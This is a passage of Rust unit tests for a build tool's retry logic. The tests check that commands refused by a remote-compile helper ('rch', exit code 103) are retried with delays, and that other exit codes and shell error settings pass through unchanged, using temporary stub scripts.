                 n=$(cat '{}' 2>/dev/null || echo 0)\n\
                 n=$((n + 1))\n\
                 echo \"$n\" > '{}'\n\
                 if [ \"$n\" -lt 3 ]; then exit 103; fi\n\
                 exit 0\n",
                counter.display(),
                counter.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();

        let fragment = retry_on_rch_refusal(
            &format!("sh {}", shell_quote(&script.to_string_lossy())),
            &[0, 0],
        );
        let output = tokio::process::Command::new("sh")
            .args(["-e", "-c"])
            .arg(&fragment)
            .output()
            .await
            .unwrap();
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(std::fs::read_to_string(&counter).unwrap().trim(), "3");
        let stderr = String::from_utf8_lossy(&output.stderr);
        let retry_lines: Vec<&str> = stderr
            .lines()
            .filter(|line| line.contains("rch refused with exit 103"))
            .collect();
        assert_eq!(retry_lines.len(), 2);
    }

    /// Exhaustion: always 103 with 3 delays gives 4 attempts and exit 103.
    #[cfg(unix)]
    #[tokio::test]
    async fn retry_on_rch_refusal_exhaustion() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let counter = dir.path().join("counter");
        let script = dir.path().join("step.sh");
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\n\
                 n=$(cat '{}' 2>/dev/null || echo 0)\n\
                 n=$((n + 1))\n\
                 echo \"$n\" > '{}'\n\
                 exit 103\n",
                counter.display(),
                counter.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();

        let fragment = retry_on_rch_refusal(
            &format!("sh {}", shell_quote(&script.to_string_lossy())),
            &[0, 0, 0],
        );
        let output = tokio::process::Command::new("sh")
            .args(["-e", "-c"])
            .arg(&fragment)
            .output()
            .await
            .unwrap();
        assert_eq!(output.status.code(), Some(103));
        assert_eq!(std::fs::read_to_string(&counter).unwrap().trim(), "4");
    }

    /// Pass-through: an attempt exiting 1, and one exiting 101, each run once
    /// and give the same exit code.
    #[cfg(unix)]
    #[tokio::test]
    async fn retry_on_rch_refusal_passthrough_non_103() {
        for code in [1, 101] {
            let fragment = retry_on_rch_refusal(&format!("exit {code}"), &[0, 0]);
            let output = tokio::process::Command::new("sh")
                .args(["-e", "-c"])
                .arg(&fragment)
                .output()
                .await
                .unwrap();
            assert_eq!(output.status.code(), Some(code));
            let stderr = String::from_utf8_lossy(&output.stderr);
            assert!(
                !stderr.contains("rch refused"),
                "exit {code} must not be retried"
            );
        }
    }

    /// A multi-command step must still stop at its first failing command under
    /// `-e`, and must not be retried.
    #[cfg(unix)]
    #[tokio::test]
    async fn retry_on_rch_refusal_preserves_sh_exit_on_error() {
        let fragment = retry_on_rch_refusal("false; echo SHOULD_NOT_PRINT", &[0, 0]);
        let output = tokio::process::Command::new("sh")
            .args(["-e", "-c"])
            .arg(&fragment)
            .output()
            .await
            .unwrap();
        assert_eq!(output.status.code(), Some(1));
        let stdout = String::from_utf8_lossy(&output.stdout);
        assert!(!stdout.contains("SHOULD_NOT_PRINT"));
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(!stderr.contains("rch refused"));
    }

    /// `pipefail` must still apply in the bash case.
    #[cfg(unix)]
    #[tokio::test]
    async fn retry_on_rch_refusal_preserves_bash_pipefail() {
        let fragment = retry_on_rch_refusal("false | true", &[0, 0]);
        let output = tokio::process::Command::new("bash")
            .args(["--noprofile", "--norc", "-eo", "pipefail", "-c"])
            .arg(&fragment)
            .output()
            .await
            .unwrap();
        assert_eq!(output.status.code(), Some(1));
    }

    /// End to end: the full `route_through_rch` output executed through real sh,
    /// with a stand-in `rch` on PATH in a temp dir. The stand-in exits 103 once,
    /// then records argv. A fake `sleep` on PATH keeps the test fast.
    #[cfg(unix)]
    #[tokio::test]
    async fn route_through_rch_retries_and_preserves_argv_boundaries() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let count = dir.path().join("count");
        let log = dir.path().join("argv.log");
        let rch = dir.path().join("rch");
        let sleep = dir.path().join("sleep");
        std::fs::write(
            &rch,
            format!(
                "#!/bin/sh\n\
                 c=$(cat '{}' 2>/dev/null || echo 0)\n\
                 c=$((c + 1))\n\
                 echo \"$c\" > '{}'\n\
                 if [ \"$c\" -eq 1 ]; then exit 103; fi\n\
                 printf '%s\\n' \"$@\" > '{}'\n\
                 exit 0\n",
                count.display(),
                count.display(),
                log.display()
            ),
        )
        .unwrap();
        std::fs::write(&sleep, "#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&rch, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::set_permissions(&sleep, std::fs::Permissions::from_mode(0o755)).unwrap();
        let path = format!(
            "{}:{}",
            dir.path().display(),
            std::env::var("PATH").unwrap_or_default()
        );

        let command = crate::actions::route_through_rch(
            &format!("{}'cargo check --locked -- -D warnings'", SH_WRAPPER_PREFIX),
            "cargo check --locked -- -D warnings",
        )
        .unwrap();

        assert!(
            command.contains("sleep 20"),
            "planned command must delay 20 s before first retry"
        );
        assert!(
            command.contains("sleep 40"),
            "planned command must delay 40 s before second retry"
        );
        assert!(
            command.contains("sleep 60"),
            "planned command must delay 60 s before third retry"
        );

        let output = tokio::process::Command::new("sh")
            .args(["-e", "-c"])
            .arg(&command)
            .env("PATH", &path)
            .output()
            .await
            .unwrap();
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );

        let argv: Vec<String> = std::fs::read_to_string(&log)
            .unwrap()
            .lines()
            .map(str::to_string)
            .collect();
        assert_eq!(
            argv,
            [
                "exec", "--", "cargo", "check", "--locked", "--", "-D", "warnings"
            ]
        );

        let stderr = String::from_utf8_lossy(&output.stderr);
        assert_eq!(
            stderr
                .lines()
                .filter(|line| line.contains("rch refused with exit 103"))
                .count(),
            1
        );
    }

    #[test]
    fn rch_rewrite_failure_is_distinguishable_from_host_policy() {
        let planner = TaxonomyPlanner::default_policy(true);
        // Neither unwrapped nor a known wrapper around the policy command.
        let failed = planner.route_step("cargo", "zsh -c 'something else'", "cargo check --locked");
        assert_eq!(failed.route, crate::policy::CommandRoute::Host);
        assert_eq!(failed.command, "zsh -c 'something else'");
        assert_eq!(
            failed.reason,
            HostReason::RchRewriteFailed {
                program: "cargo".to_string(),
                subcommand: "check".to_string()
            }
        );
        // Unselected subcommand: host by policy, no warning.
        let policy = planner.route_step("cargo", "cargo fmt", "cargo fmt");
        assert_eq!(policy.reason, HostReason::Policy);
        // rch unavailable: host by policy.
        let off = TaxonomyPlanner::default_policy(false).route_step(
            "cargo",
            "cargo check",
            "cargo check",
        );
        assert_eq!(off.reason, HostReason::Policy);
        // Success.
        let ok = planner.route_step("cargo", "cargo check", "cargo check");
        assert_eq!(ok.reason, HostReason::NotHost);
        assert_eq!(ok.route, crate::policy::CommandRoute::Rch);
    }
}
